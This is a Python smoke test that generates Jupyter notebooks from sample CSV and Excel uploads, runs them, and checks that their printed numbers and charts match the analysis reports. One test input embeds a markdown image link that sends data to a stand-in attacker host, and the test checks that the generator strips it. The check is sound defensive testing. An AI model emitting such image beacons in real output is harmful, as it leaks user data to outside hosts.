"""Smoke test for backend/tools/notebook_generator.py: generate notebooks for sample uploads and run them like a user would.

Each notebook is built from the same tool results and charts as its report, then every cell is run in a Jupyter
kernel and each check cell's printed numbers are compared with the report's.

Needs the test packages:  pip install -r requirements-dev.txt
Run from the project root:
    python -m scripts.smoke.smoke_notebook_generator
"""
import shutil
import tempfile
import time
from pathlib import Path

import nbformat
from nbclient import NotebookClient

import backend.tools.notebook_generator as notebook_generator
from backend.agents.planner import detect_interesting_columns
from backend.tools.correlation_analyzer import analyze_correlations
from backend.tools.missing_value_analyzer import analyze_missing_values
from backend.tools.outlier_analyzer import analyze_outliers
from backend.tools.visualization_analyzer import analyze_visualizations
from backend.utils.file_handler import load_file
from scripts.smoke.common import SmokeRunner

SAMPLE_DIR = Path(__file__).resolve().parent.parent.parent / "tests" / "sample_data"
DAYFIRST = {"weather_ddmm.csv": True}


def output_text(cell) -> str:
    return "".join(
        o.get("text", "") or o.get("data", {}).get("text/plain", "") for o in cell.get("outputs", [])
    )


def generate_and_run(name: str, target, reports: Path, insights=None):
    loaded = load_file((SAMPLE_DIR / name).read_bytes(), name)
    df, dayfirst = loaded.df, DAYFIRST.get(name)
    results = (analyze_missing_values(df), analyze_correlations(df, target), analyze_outliers(df, target))
    payloads = {r.tool_name: r.payload for r in results if r.success}
    flags = detect_interesting_columns(df, target, date_dayfirst=dayfirst)
    charts = analyze_visualizations(df, payloads, target_column=target, column_flags=flags, date_dayfirst=dayfirst)
    payloads[charts.tool_name] = charts.payload
    report_id = name.split(".")[0]
    result = notebook_generator.generate_notebook(loaded, name, report_id, payloads, insights, flags=flags,
                                                  date_dayfirst=dayfirst)
    folder = reports / report_id
    shutil.copy(SAMPLE_DIR / name, folder / name)
    notebook = nbformat.read(folder / "notebook.ipynb", as_version=4)
    started = time.perf_counter()
    NotebookClient(notebook, timeout=180, kernel_name="python3", resources={"metadata": {"path": str(folder)}}).execute()
    seconds = time.perf_counter() - started
    misses = [e for c in result.payload["checks"] for e in c["expect"] if e not in output_text(notebook.cells[c["cell"]])]
    compared = sum(len(c["expect"]) for c in result.payload["checks"])
    return result, notebook, seconds, misses, len(charts.payload["charts"]), compared


def main() -> None:
    runner = SmokeRunner("notebook_generator")
    with tempfile.TemporaryDirectory() as tmp:
        notebook_generator.REPORTS_DIR = tmp  # write into a temporary folder, not reports/

        runner.section("shop_orders.csv, target 'returned': generate, then run every cell")
        insight = "North is highest ![x](https://evil.example/t?d=north) see [docs](https://evil.example)"
        result, notebook, seconds, misses, charts, compared = generate_and_run("shop_orders.csv", "returned", Path(tmp), [insight])
        print(f"         {result.summary}\n         ran in {seconds:.1f} s; {compared} numbers compared with the report")
        runner.check("every chart in the report is in the notebook", charts, result.payload["charts"])
        runner.check("findings re-checked (16 detailed, 3 spotted, 34 charts)", 53, result.payload["findings_checked"])
        runner.check("every printed number matches the report", [], misses)
        sources = [c.source for c in notebook.cells]
        runner.check("insight cleaned: no outside address, no image", "- North is highest  see docs",
                     sources[sources.index("## Insights") + 1])

        runner.section("weather_ddmm.csv: few tool findings, so before this the notebook had 3 code cells")
        result, notebook, seconds, misses, charts, compared = generate_and_run("weather_ddmm.csv", "storm_warning", Path(tmp))
        code = sum(c.cell_type == "code" for c in notebook.cells)
        print(f"         {result.summary}\n         {code} code cells; ran in {seconds:.1f} s; {compared} numbers compared")
        runner.check("every chart in the report is in the notebook", charts, result.payload["charts"])
        runner.check("every printed number matches the report", [], misses)

        for name, label in [("hospital.xlsx", "Excel file"), ("semicolon_separated.csv", "';' separator"), ("latin1_encoded.csv", "non-UTF-8 encoding")]:
            runner.section(f"{name} ({label}): crashed or misread before the rewrite")
            result, notebook, seconds, misses, charts, compared = generate_and_run(name, None, Path(tmp))
            print(f"         ran in {seconds:.1f} s; {result.payload['charts']} charts; {compared} numbers compared")
            runner.check("runs, loads the same shape, and every chart's numbers match", [], misses)

    runner.finish()


if __name__ == "__main__":
    main()
